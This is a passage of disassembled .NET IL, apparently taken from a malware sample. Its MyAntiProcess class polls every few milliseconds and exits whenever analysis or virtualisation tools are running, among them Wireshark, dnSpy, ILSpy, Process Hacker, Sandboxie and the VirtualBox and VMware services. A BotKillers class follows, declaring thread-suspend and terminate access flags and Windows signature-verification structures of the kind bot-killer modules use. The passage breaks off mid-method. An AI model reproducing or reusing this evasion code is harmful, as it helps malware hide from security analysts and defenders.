    IL_0083:  ldloc.s    V_25
    IL_0085:  ldc.i4.1
    IL_0086:  add.ovf
    IL_0087:  stloc.s    V_25
    IL_0089:  ldloc.s    V_25
    IL_008b:  ldloc.s    V_24
    IL_008d:  ldlen
    IL_008e:  conv.i4
    IL_008f:  clt
    IL_0091:  stloc.s    V_26
    IL_0093:  ldloc.s    V_26
    IL_0095:  brtrue.s   IL_0076

    IL_0097:  ldstr      "wireshark"
    IL_009c:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_00a1:  stloc.s    V_27
    IL_00a3:  ldc.i4.0
    IL_00a4:  stloc.s    V_28
    IL_00a6:  br.s       IL_00bb

    IL_00a8:  ldloc.s    V_27
    IL_00aa:  ldloc.s    V_28
    IL_00ac:  ldelem.ref
    IL_00ad:  stloc.3
    IL_00ae:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_00b3:  nop
    IL_00b4:  nop
    IL_00b5:  ldloc.s    V_28
    IL_00b7:  ldc.i4.1
    IL_00b8:  add.ovf
    IL_00b9:  stloc.s    V_28
    IL_00bb:  ldloc.s    V_28
    IL_00bd:  ldloc.s    V_27
    IL_00bf:  ldlen
    IL_00c0:  conv.i4
    IL_00c1:  clt
    IL_00c3:  stloc.s    V_29
    IL_00c5:  ldloc.s    V_29
    IL_00c7:  brtrue.s   IL_00a8

    IL_00c9:  ldstr      "apateDNS"
    IL_00ce:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_00d3:  stloc.s    V_30
    IL_00d5:  ldc.i4.0
    IL_00d6:  stloc.s    V_31
    IL_00d8:  br.s       IL_00ee

    IL_00da:  ldloc.s    V_30
    IL_00dc:  ldloc.s    V_31
    IL_00de:  ldelem.ref
    IL_00df:  stloc.s    process5
    IL_00e1:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_00e6:  nop
    IL_00e7:  nop
    IL_00e8:  ldloc.s    V_31
    IL_00ea:  ldc.i4.1
    IL_00eb:  add.ovf
    IL_00ec:  stloc.s    V_31
    IL_00ee:  ldloc.s    V_31
    IL_00f0:  ldloc.s    V_30
    IL_00f2:  ldlen
    IL_00f3:  conv.i4
    IL_00f4:  clt
    IL_00f6:  stloc.s    V_32
    IL_00f8:  ldloc.s    V_32
    IL_00fa:  brtrue.s   IL_00da

    IL_00fc:  ldstr      "IPBlocker"
    IL_0101:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0106:  stloc.s    V_33
    IL_0108:  ldc.i4.0
    IL_0109:  stloc.s    V_34
    IL_010b:  br.s       IL_0121

    IL_010d:  ldloc.s    V_33
    IL_010f:  ldloc.s    V_34
    IL_0111:  ldelem.ref
    IL_0112:  stloc.s    process6
    IL_0114:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_0119:  nop
    IL_011a:  nop
    IL_011b:  ldloc.s    V_34
    IL_011d:  ldc.i4.1
    IL_011e:  add.ovf
    IL_011f:  stloc.s    V_34
    IL_0121:  ldloc.s    V_34
    IL_0123:  ldloc.s    V_33
    IL_0125:  ldlen
    IL_0126:  conv.i4
    IL_0127:  clt
    IL_0129:  stloc.s    V_35
    IL_012b:  ldloc.s    V_35
    IL_012d:  brtrue.s   IL_010d

    IL_012f:  ldstr      "TiGeR-Firewall"
    IL_0134:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0139:  stloc.s    V_36
    IL_013b:  ldc.i4.0
    IL_013c:  stloc.s    V_37
    IL_013e:  br.s       IL_0154

    IL_0140:  ldloc.s    V_36
    IL_0142:  ldloc.s    V_37
    IL_0144:  ldelem.ref
    IL_0145:  stloc.s    process7
    IL_0147:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_014c:  nop
    IL_014d:  nop
    IL_014e:  ldloc.s    V_37
    IL_0150:  ldc.i4.1
    IL_0151:  add.ovf
    IL_0152:  stloc.s    V_37
    IL_0154:  ldloc.s    V_37
    IL_0156:  ldloc.s    V_36
    IL_0158:  ldlen
    IL_0159:  conv.i4
    IL_015a:  clt
    IL_015c:  stloc.s    V_38
    IL_015e:  ldloc.s    V_38
    IL_0160:  brtrue.s   IL_0140

    IL_0162:  ldstr      "smsniff"
    IL_0167:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_016c:  stloc.s    V_39
    IL_016e:  ldc.i4.0
    IL_016f:  stloc.s    V_40
    IL_0171:  br.s       IL_0187

    IL_0173:  ldloc.s    V_39
    IL_0175:  ldloc.s    V_40
    IL_0177:  ldelem.ref
    IL_0178:  stloc.s    process8
    IL_017a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_017f:  nop
    IL_0180:  nop
    IL_0181:  ldloc.s    V_40
    IL_0183:  ldc.i4.1
    IL_0184:  add.ovf
    IL_0185:  stloc.s    V_40
    IL_0187:  ldloc.s    V_40
    IL_0189:  ldloc.s    V_39
    IL_018b:  ldlen
    IL_018c:  conv.i4
    IL_018d:  clt
    IL_018f:  stloc.s    V_41
    IL_0191:  ldloc.s    V_41
    IL_0193:  brtrue.s   IL_0173

    IL_0195:  ldstr      "exeinfoPE"
    IL_019a:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_019f:  stloc.s    V_42
    IL_01a1:  ldc.i4.0
    IL_01a2:  stloc.s    V_43
    IL_01a4:  br.s       IL_01ba

    IL_01a6:  ldloc.s    V_42
    IL_01a8:  ldloc.s    V_43
    IL_01aa:  ldelem.ref
    IL_01ab:  stloc.s    process9
    IL_01ad:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_01b2:  nop
    IL_01b3:  nop
    IL_01b4:  ldloc.s    V_43
    IL_01b6:  ldc.i4.1
    IL_01b7:  add.ovf
    IL_01b8:  stloc.s    V_43
    IL_01ba:  ldloc.s    V_43
    IL_01bc:  ldloc.s    V_42
    IL_01be:  ldlen
    IL_01bf:  conv.i4
    IL_01c0:  clt
    IL_01c2:  stloc.s    V_44
    IL_01c4:  ldloc.s    V_44
    IL_01c6:  brtrue.s   IL_01a6

    IL_01c8:  ldstr      "NetSnifferCs"
    IL_01cd:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_01d2:  stloc.s    V_45
    IL_01d4:  ldc.i4.0
    IL_01d5:  stloc.s    V_46
    IL_01d7:  br.s       IL_01ed

    IL_01d9:  ldloc.s    V_45
    IL_01db:  ldloc.s    V_46
    IL_01dd:  ldelem.ref
    IL_01de:  stloc.s    process10
    IL_01e0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_01e5:  nop
    IL_01e6:  nop
    IL_01e7:  ldloc.s    V_46
    IL_01e9:  ldc.i4.1
    IL_01ea:  add.ovf
    IL_01eb:  stloc.s    V_46
    IL_01ed:  ldloc.s    V_46
    IL_01ef:  ldloc.s    V_45
    IL_01f1:  ldlen
    IL_01f2:  conv.i4
    IL_01f3:  clt
    IL_01f5:  stloc.s    V_47
    IL_01f7:  ldloc.s    V_47
    IL_01f9:  brtrue.s   IL_01d9

    IL_01fb:  ldstr      "Sandboxie Control"
    IL_0200:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0205:  stloc.s    V_48
    IL_0207:  ldc.i4.0
    IL_0208:  stloc.s    V_49
    IL_020a:  br.s       IL_0220

    IL_020c:  ldloc.s    V_48
    IL_020e:  ldloc.s    V_49
    IL_0210:  ldelem.ref
    IL_0211:  stloc.s    process11
    IL_0213:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_0218:  nop
    IL_0219:  nop
    IL_021a:  ldloc.s    V_49
    IL_021c:  ldc.i4.1
    IL_021d:  add.ovf
    IL_021e:  stloc.s    V_49
    IL_0220:  ldloc.s    V_49
    IL_0222:  ldloc.s    V_48
    IL_0224:  ldlen
    IL_0225:  conv.i4
    IL_0226:  clt
    IL_0228:  stloc.s    V_50
    IL_022a:  ldloc.s    V_50
    IL_022c:  brtrue.s   IL_020c

    IL_022e:  ldstr      "processhacker"
    IL_0233:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0238:  stloc.s    V_51
    IL_023a:  ldc.i4.0
    IL_023b:  stloc.s    V_52
    IL_023d:  br.s       IL_0253

    IL_023f:  ldloc.s    V_51
    IL_0241:  ldloc.s    V_52
    IL_0243:  ldelem.ref
    IL_0244:  stloc.s    process12
    IL_0246:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_024b:  nop
    IL_024c:  nop
    IL_024d:  ldloc.s    V_52
    IL_024f:  ldc.i4.1
    IL_0250:  add.ovf
    IL_0251:  stloc.s    V_52
    IL_0253:  ldloc.s    V_52
    IL_0255:  ldloc.s    V_51
    IL_0257:  ldlen
    IL_0258:  conv.i4
    IL_0259:  clt
    IL_025b:  stloc.s    V_53
    IL_025d:  ldloc.s    V_53
    IL_025f:  brtrue.s   IL_023f

    IL_0261:  ldstr      "dnSpy"
    IL_0266:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_026b:  stloc.s    V_54
    IL_026d:  ldc.i4.0
    IL_026e:  stloc.s    V_55
    IL_0270:  br.s       IL_0286

    IL_0272:  ldloc.s    V_54
    IL_0274:  ldloc.s    V_55
    IL_0276:  ldelem.ref
    IL_0277:  stloc.s    process15
    IL_0279:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_027e:  nop
    IL_027f:  nop
    IL_0280:  ldloc.s    V_55
    IL_0282:  ldc.i4.1
    IL_0283:  add.ovf
    IL_0284:  stloc.s    V_55
    IL_0286:  ldloc.s    V_55
    IL_0288:  ldloc.s    V_54
    IL_028a:  ldlen
    IL_028b:  conv.i4
    IL_028c:  clt
    IL_028e:  stloc.s    V_56
    IL_0290:  ldloc.s    V_56
    IL_0292:  brtrue.s   IL_0272

    IL_0294:  ldstr      "CodeReflect"
    IL_0299:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_029e:  stloc.s    V_57
    IL_02a0:  ldc.i4.0
    IL_02a1:  stloc.s    V_58
    IL_02a3:  br.s       IL_02b9

    IL_02a5:  ldloc.s    V_57
    IL_02a7:  ldloc.s    V_58
    IL_02a9:  ldelem.ref
    IL_02aa:  stloc.s    process16
    IL_02ac:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_02b1:  nop
    IL_02b2:  nop
    IL_02b3:  ldloc.s    V_58
    IL_02b5:  ldc.i4.1
    IL_02b6:  add.ovf
    IL_02b7:  stloc.s    V_58
    IL_02b9:  ldloc.s    V_58
    IL_02bb:  ldloc.s    V_57
    IL_02bd:  ldlen
    IL_02be:  conv.i4
    IL_02bf:  clt
    IL_02c1:  stloc.s    V_59
    IL_02c3:  ldloc.s    V_59
    IL_02c5:  brtrue.s   IL_02a5

    IL_02c7:  ldstr      "Reflector"
    IL_02cc:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_02d1:  stloc.s    V_60
    IL_02d3:  ldc.i4.0
    IL_02d4:  stloc.s    V_61
    IL_02d6:  br.s       IL_02ec

    IL_02d8:  ldloc.s    V_60
    IL_02da:  ldloc.s    V_61
    IL_02dc:  ldelem.ref
    IL_02dd:  stloc.s    process17
    IL_02df:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_02e4:  nop
    IL_02e5:  nop
    IL_02e6:  ldloc.s    V_61
    IL_02e8:  ldc.i4.1
    IL_02e9:  add.ovf
    IL_02ea:  stloc.s    V_61
    IL_02ec:  ldloc.s    V_61
    IL_02ee:  ldloc.s    V_60
    IL_02f0:  ldlen
    IL_02f1:  conv.i4
    IL_02f2:  clt
    IL_02f4:  stloc.s    V_62
    IL_02f6:  ldloc.s    V_62
    IL_02f8:  brtrue.s   IL_02d8

    IL_02fa:  ldstr      "ILSpy"
    IL_02ff:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0304:  stloc.s    V_63
    IL_0306:  ldc.i4.0
    IL_0307:  stloc.s    V_64
    IL_0309:  br.s       IL_031f

    IL_030b:  ldloc.s    V_63
    IL_030d:  ldloc.s    V_64
    IL_030f:  ldelem.ref
    IL_0310:  stloc.s    process18
    IL_0312:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_0317:  nop
    IL_0318:  nop
    IL_0319:  ldloc.s    V_64
    IL_031b:  ldc.i4.1
    IL_031c:  add.ovf
    IL_031d:  stloc.s    V_64
    IL_031f:  ldloc.s    V_64
    IL_0321:  ldloc.s    V_63
    IL_0323:  ldlen
    IL_0324:  conv.i4
    IL_0325:  clt
    IL_0327:  stloc.s    V_65
    IL_0329:  ldloc.s    V_65
    IL_032b:  brtrue.s   IL_030b

    IL_032d:  ldstr      "VGAuthService"
    IL_0332:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_0337:  stloc.s    V_66
    IL_0339:  ldc.i4.0
    IL_033a:  stloc.s    V_67
    IL_033c:  br.s       IL_0352

    IL_033e:  ldloc.s    V_66
    IL_0340:  ldloc.s    V_67
    IL_0342:  ldelem.ref
    IL_0343:  stloc.s    process19
    IL_0345:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_034a:  nop
    IL_034b:  nop
    IL_034c:  ldloc.s    V_67
    IL_034e:  ldc.i4.1
    IL_034f:  add.ovf
    IL_0350:  stloc.s    V_67
    IL_0352:  ldloc.s    V_67
    IL_0354:  ldloc.s    V_66
    IL_0356:  ldlen
    IL_0357:  conv.i4
    IL_0358:  clt
    IL_035a:  stloc.s    V_68
    IL_035c:  ldloc.s    V_68
    IL_035e:  brtrue.s   IL_033e

    IL_0360:  ldstr      "VBoxService"
    IL_0365:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcessesByName(string)
    IL_036a:  stloc.s    V_69
    IL_036c:  ldc.i4.0
    IL_036d:  stloc.s    V_70
    IL_036f:  br.s       IL_0385

    IL_0371:  ldloc.s    V_69
    IL_0373:  ldloc.s    V_70
    IL_0375:  ldelem.ref
    IL_0376:  stloc.s    process20
    IL_0378:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_037d:  nop
    IL_037e:  nop
    IL_037f:  ldloc.s    V_70
    IL_0381:  ldc.i4.1
    IL_0382:  add.ovf
    IL_0383:  stloc.s    V_70
    IL_0385:  ldloc.s    V_70
    IL_0387:  ldloc.s    V_69
    IL_0389:  ldlen
    IL_038a:  conv.i4
    IL_038b:  clt
    IL_038d:  stloc.s    V_71
    IL_038f:  ldloc.s    V_71
    IL_0391:  brtrue.s   IL_0371

    IL_0393:  ret
  } // end of method MyAntiProcess::Handler

  .method public static void  Start() cil managed
  {
    // Code size       56 (0x38)
    .maxstack  8
    IL_0000:  nop
    IL_0001:  ldc.r8     5.
    IL_000a:  newobj     instance void [System]System.Timers.Timer::.ctor(float64)
    IL_000f:  stsfld     class [System]System.Timers.Timer MyAntiProcess::Timer
    IL_0014:  ldsfld     class [System]System.Timers.Timer MyAntiProcess::Timer
    IL_0019:  ldnull
    IL_001a:  ldftn      void MyAntiProcess::Handler(object,
                                                     class [System]System.Timers.ElapsedEventArgs)
    IL_0020:  newobj     instance void [System]System.Timers.ElapsedEventHandler::.ctor(object,
                                                                                        native int)
    IL_0025:  callvirt   instance void [System]System.Timers.Timer::add_Elapsed(class [System]System.Timers.ElapsedEventHandler)
    IL_002a:  nop
    IL_002b:  ldsfld     class [System]System.Timers.Timer MyAntiProcess::Timer
    IL_0030:  ldc.i4.1
    IL_0031:  callvirt   instance void [System]System.Timers.Timer::set_Enabled(bool)
    IL_0036:  nop
    IL_0037:  ret
  } // end of method MyAntiProcess::Start

} // end of class MyAntiProcess

.class private auto ansi sealed beforefieldinit BotKillers
       extends [mscorlib]System.Object
{
  .custom instance void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.StandardModuleAttribute::.ctor() = ( 01 00 00 00 ) 
  .class auto ansi sealed nested public ThreadAccess
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname int32 value__
    .field public static literal valuetype BotKillers/ThreadAccess DIRECT_IMPERSONATION = int32(0x00000200)
    .field public static literal valuetype BotKillers/ThreadAccess GET_CONTEXT = int32(0x00000008)
    .field public static literal valuetype BotKillers/ThreadAccess IMPERSONATE = int32(0x00000100)
    .field public static literal valuetype BotKillers/ThreadAccess QUERY_INFORMATION = int32(0x00000040)
    .field public static literal valuetype BotKillers/ThreadAccess SET_CONTEXT = int32(0x00000010)
    .field public static literal valuetype BotKillers/ThreadAccess SET_INFORMATION = int32(0x00000020)
    .field public static literal valuetype BotKillers/ThreadAccess SET_THREAD_TOKEN = int32(0x00000080)
    .field public static literal valuetype BotKillers/ThreadAccess SUSPEND_RESUME = int32(0x00000002)
    .field public static literal valuetype BotKillers/ThreadAccess TERMINATE = int32(0x00000001)
  } // end of class ThreadAccess

  .class auto ansi sealed nested public WinTrustDataUIChoice
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataUIChoice All = uint32(0x00000001)
    .field public static literal valuetype BotKillers/WinTrustDataUIChoice None = uint32(0x00000002)
    .field public static literal valuetype BotKillers/WinTrustDataUIChoice NoBad = uint32(0x00000003)
    .field public static literal valuetype BotKillers/WinTrustDataUIChoice NoGood = uint32(0x00000004)
  } // end of class WinTrustDataUIChoice

  .class auto ansi sealed nested public WinTrustDataRevocationChecks
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataRevocationChecks None = uint32(0x00000000)
    .field public static literal valuetype BotKillers/WinTrustDataRevocationChecks WholeChain = uint32(0x00000001)
  } // end of class WinTrustDataRevocationChecks

  .class auto ansi sealed nested public WinTrustDataChoice
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataChoice File = uint32(0x00000001)
    .field public static literal valuetype BotKillers/WinTrustDataChoice Catalog = uint32(0x00000002)
    .field public static literal valuetype BotKillers/WinTrustDataChoice Blob = uint32(0x00000003)
    .field public static literal valuetype BotKillers/WinTrustDataChoice Signer = uint32(0x00000004)
    .field public static literal valuetype BotKillers/WinTrustDataChoice Certificate = uint32(0x00000005)
  } // end of class WinTrustDataChoice

  .class auto ansi sealed nested public WinTrustDataStateAction
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataStateAction Ignore = uint32(0x00000000)
    .field public static literal valuetype BotKillers/WinTrustDataStateAction Verify = uint32(0x00000001)
    .field public static literal valuetype BotKillers/WinTrustDataStateAction Close = uint32(0x00000002)
    .field public static literal valuetype BotKillers/WinTrustDataStateAction AutoCache = uint32(0x00000003)
    .field public static literal valuetype BotKillers/WinTrustDataStateAction AutoCacheFlush = uint32(0x00000004)
  } // end of class WinTrustDataStateAction

  .class auto ansi sealed nested public WinTrustDataProvFlags
         extends [mscorlib]System.Enum
  {
    .custom instance void [mscorlib]System.FlagsAttribute::.ctor() = ( 01 00 00 00 ) 
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags UseIe4TrustFlag = uint32(0x00000001)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags NoIe4ChainFlag = uint32(0x00000002)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags NoPolicyUsageFlag = uint32(0x00000004)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags RevocationCheckNone = uint32(0x00000010)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags RevocationCheckEndCert = uint32(0x00000020)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags RevocationCheckChain = uint32(0x00000040)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags RevocationCheckChainExcludeRoot = uint32(0x00000080)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags SaferFlag = uint32(0x00000100)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags HashOnlyFlag = uint32(0x00000200)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags UseDefaultOsverCheck = uint32(0x00000400)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags LifetimeSigningFlag = uint32(0x00000800)
    .field public static literal valuetype BotKillers/WinTrustDataProvFlags CacheOnlyUrlRetrieval = uint32(0x00001000)
  } // end of class WinTrustDataProvFlags

  .class auto ansi sealed nested public WinTrustDataUIContext
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname uint32 value__
    .field public static literal valuetype BotKillers/WinTrustDataUIContext Execute = uint32(0x00000000)
    .field public static literal valuetype BotKillers/WinTrustDataUIContext Install = uint32(0x00000001)
  } // end of class WinTrustDataUIContext

  .class sequential unicode nested public WinTrustFileInfo
         extends [mscorlib]System.Object
  {
    .field private int32 StructSize
    .field private native int pszFilePath
    .field private native int hFile
    .field private native int pgKnownSubject
    .method public specialname rtspecialname 
            instance void  .ctor(string _filePath) cil managed
    {
      // Code size       64 (0x40)
      .maxstack  2
      IL_0000:  nop
      IL_0001:  ldarg.0
      IL_0002:  call       instance void [mscorlib]System.Object::.ctor()
      IL_0007:  nop
      IL_0008:  ldarg.0
      IL_0009:  ldtoken    BotKillers/WinTrustFileInfo
      IL_000e:  call       class [mscorlib]System.Type [mscorlib]System.Type::GetTypeFromHandle(valuetype [mscorlib]System.RuntimeTypeHandle)
      IL_0013:  call       int32 [mscorlib]System.Runtime.InteropServices.Marshal::SizeOf(class [mscorlib]System.Type)
      IL_0018:  stfld      int32 BotKillers/WinTrustFileInfo::StructSize
      IL_001d:  ldarg.0
      IL_001e:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_0023:  stfld      native int BotKillers/WinTrustFileInfo::hFile
      IL_0028:  ldarg.0
      IL_0029:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_002e:  stfld      native int BotKillers/WinTrustFileInfo::pgKnownSubject
      IL_0033:  ldarg.0
      IL_0034:  ldarg.1
      IL_0035:  call       native int [mscorlib]System.Runtime.InteropServices.Marshal::StringToCoTaskMemAuto(string)
      IL_003a:  stfld      native int BotKillers/WinTrustFileInfo::pszFilePath
      IL_003f:  ret
    } // end of method WinTrustFileInfo::.ctor

    .method family hidebysig strict virtual 
            instance void  Finalize() cil managed
    {
      // Code size       27 (0x1b)
      .maxstack  1
      IL_0000:  nop
      .try
      {
        IL_0001:  nop
        IL_0002:  ldarg.0
        IL_0003:  ldfld      native int BotKillers/WinTrustFileInfo::pszFilePath
        IL_0008:  call       void [mscorlib]System.Runtime.InteropServices.Marshal::FreeCoTaskMem(native int)
        IL_000d:  nop
        IL_000e:  leave.s    IL_0019

      }  // end .try
      finally
      {
        IL_0010:  nop
        IL_0011:  ldarg.0
        IL_0012:  call       instance void [mscorlib]System.Object::Finalize()
        IL_0017:  nop
        IL_0018:  endfinally
      }  // end handler
      IL_0019:  nop
      IL_001a:  ret
    } // end of method WinTrustFileInfo::Finalize

  } // end of class WinTrustFileInfo

  .class sequential unicode nested public WinTrustData
         extends [mscorlib]System.Object
  {
    .field private int32 StructSize
    .field private native int PolicyCallbackData
    .field private native int SIPClientData
    .field private valuetype BotKillers/WinTrustDataUIChoice UIChoice
    .field private valuetype BotKillers/WinTrustDataRevocationChecks RevocationChecks
    .field private valuetype BotKillers/WinTrustDataChoice UnionChoice
    .field private native int FileInfoPtr
    .field private valuetype BotKillers/WinTrustDataStateAction StateAction
    .field private native int StateData
    .field private string URLReference
    .field private valuetype BotKillers/WinTrustDataProvFlags ProvFlags
    .field private valuetype BotKillers/WinTrustDataUIContext UIContext
    .method public specialname rtspecialname 
            instance void  .ctor(string _fileName) cil managed
    {
      // Code size       163 (0xa3)
      .maxstack  3
      .locals init ([0] class BotKillers/WinTrustFileInfo wtfiData)
      IL_0000:  nop
      IL_0001:  ldarg.0
      IL_0002:  call       instance void [mscorlib]System.Object::.ctor()
      IL_0007:  nop
      IL_0008:  ldarg.0
      IL_0009:  ldtoken    BotKillers/WinTrustData
      IL_000e:  call       class [mscorlib]System.Type [mscorlib]System.Type::GetTypeFromHandle(valuetype [mscorlib]System.RuntimeTypeHandle)
      IL_0013:  call       int32 [mscorlib]System.Runtime.InteropServices.Marshal::SizeOf(class [mscorlib]System.Type)
      IL_0018:  stfld      int32 BotKillers/WinTrustData::StructSize
      IL_001d:  ldarg.0
      IL_001e:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_0023:  stfld      native int BotKillers/WinTrustData::PolicyCallbackData
      IL_0028:  ldarg.0
      IL_0029:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_002e:  stfld      native int BotKillers/WinTrustData::SIPClientData
      IL_0033:  ldarg.0
      IL_0034:  ldc.i4.2
      IL_0035:  stfld      valuetype BotKillers/WinTrustDataUIChoice BotKillers/WinTrustData::UIChoice
      IL_003a:  ldarg.0
      IL_003b:  ldc.i4.0
      IL_003c:  stfld      valuetype BotKillers/WinTrustDataRevocationChecks BotKillers/WinTrustData::RevocationChecks
      IL_0041:  ldarg.0
      IL_0042:  ldc.i4.1
      IL_0043:  stfld      valuetype BotKillers/WinTrustDataChoice BotKillers/WinTrustData::UnionChoice
      IL_0048:  ldarg.0
      IL_0049:  ldc.i4.0
      IL_004a:  stfld      valuetype BotKillers/WinTrustDataStateAction BotKillers/WinTrustData::StateAction
      IL_004f:  ldarg.0
      IL_0050:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_0055:  stfld      native int BotKillers/WinTrustData::StateData
      IL_005a:  ldarg.0
      IL_005b:  ldnull
      IL_005c:  stfld      string BotKillers/WinTrustData::URLReference
      IL_0061:  ldarg.0
      IL_0062:  ldc.i4     0x100
      IL_0067:  stfld      valuetype BotKillers/WinTrustDataProvFlags BotKillers/WinTrustData::ProvFlags
      IL_006c:  ldarg.0
      IL_006d:  ldc.i4.0
      IL_006e:  stfld      valuetype BotKillers/WinTrustDataUIContext BotKillers/WinTrustData::UIContext
      IL_0073:  ldarg.1
      IL_0074:  newobj     instance void BotKillers/WinTrustFileInfo::.ctor(string)
      IL_0079:  stloc.0
      IL_007a:  ldarg.0
      IL_007b:  ldtoken    BotKillers/WinTrustFileInfo
      IL_0080:  call       class [mscorlib]System.Type [mscorlib]System.Type::GetTypeFromHandle(valuetype [mscorlib]System.RuntimeTypeHandle)
      IL_0085:  call       int32 [mscorlib]System.Runtime.InteropServices.Marshal::SizeOf(class [mscorlib]System.Type)
      IL_008a:  call       native int [mscorlib]System.Runtime.InteropServices.Marshal::AllocCoTaskMem(int32)
      IL_008f:  stfld      native int BotKillers/WinTrustData::FileInfoPtr
      IL_0094:  ldloc.0
      IL_0095:  ldarg.0
      IL_0096:  ldfld      native int BotKillers/WinTrustData::FileInfoPtr
      IL_009b:  ldc.i4.0
      IL_009c:  call       void [mscorlib]System.Runtime.InteropServices.Marshal::StructureToPtr(object,
                                                                                                 native int,
                                                                                                 bool)
      IL_00a1:  nop
      IL_00a2:  ret
    } // end of method WinTrustData::.ctor

    .method family hidebysig strict virtual 
            instance void  Finalize() cil managed
    {
      // Code size       27 (0x1b)
      .maxstack  1
      IL_0000:  nop
      .try
      {
        IL_0001:  nop
        IL_0002:  ldarg.0
        IL_0003:  ldfld      native int BotKillers/WinTrustData::FileInfoPtr
        IL_0008:  call       void [mscorlib]System.Runtime.InteropServices.Marshal::FreeCoTaskMem(native int)
        IL_000d:  nop
        IL_000e:  leave.s    IL_0019

      }  // end .try
      finally
      {
        IL_0010:  nop
        IL_0011:  ldarg.0
        IL_0012:  call       instance void [mscorlib]System.Object::Finalize()
        IL_0017:  nop
        IL_0018:  endfinally
      }  // end handler
      IL_0019:  nop
      IL_001a:  ret
    } // end of method WinTrustData::Finalize

  } // end of class WinTrustData

  .class auto ansi sealed nested public WinVerifyTrustResult
         extends [mscorlib]System.Enum
  {
    .field public specialname rtspecialname int32 value__
    .field public static literal valuetype BotKillers/WinVerifyTrustResult Success = int32(0x00000000)
    .field public static literal valuetype BotKillers/WinVerifyTrustResult ProviderUnknown = int32(0x800B0001)
    .field public static literal valuetype BotKillers/WinVerifyTrustResult ActionUnknown = int32(0x800B0002)
    .field public static literal valuetype BotKillers/WinVerifyTrustResult SubjectFormUnknown = int32(0x800B0003)
    .field public static literal valuetype BotKillers/WinVerifyTrustResult SubjectNotTrusted = int32(0x800B0004)
  } // end of class WinVerifyTrustResult

  .class auto ansi sealed nested public beforefieldinit WinTrust
         extends [mscorlib]System.Object
  {
    .field private static initonly native int INVALID_HANDLE_VALUE
    .field private static literal string WINTRUST_ACTION_GENERIC_VERIFY_V2 = "{00AAC56B-CD44-11d0-8CC2-00C04FC295EE}"
    .method private specialname rtspecialname static 
            void  .cctor() cil managed
    {
      // Code size       12 (0xc)
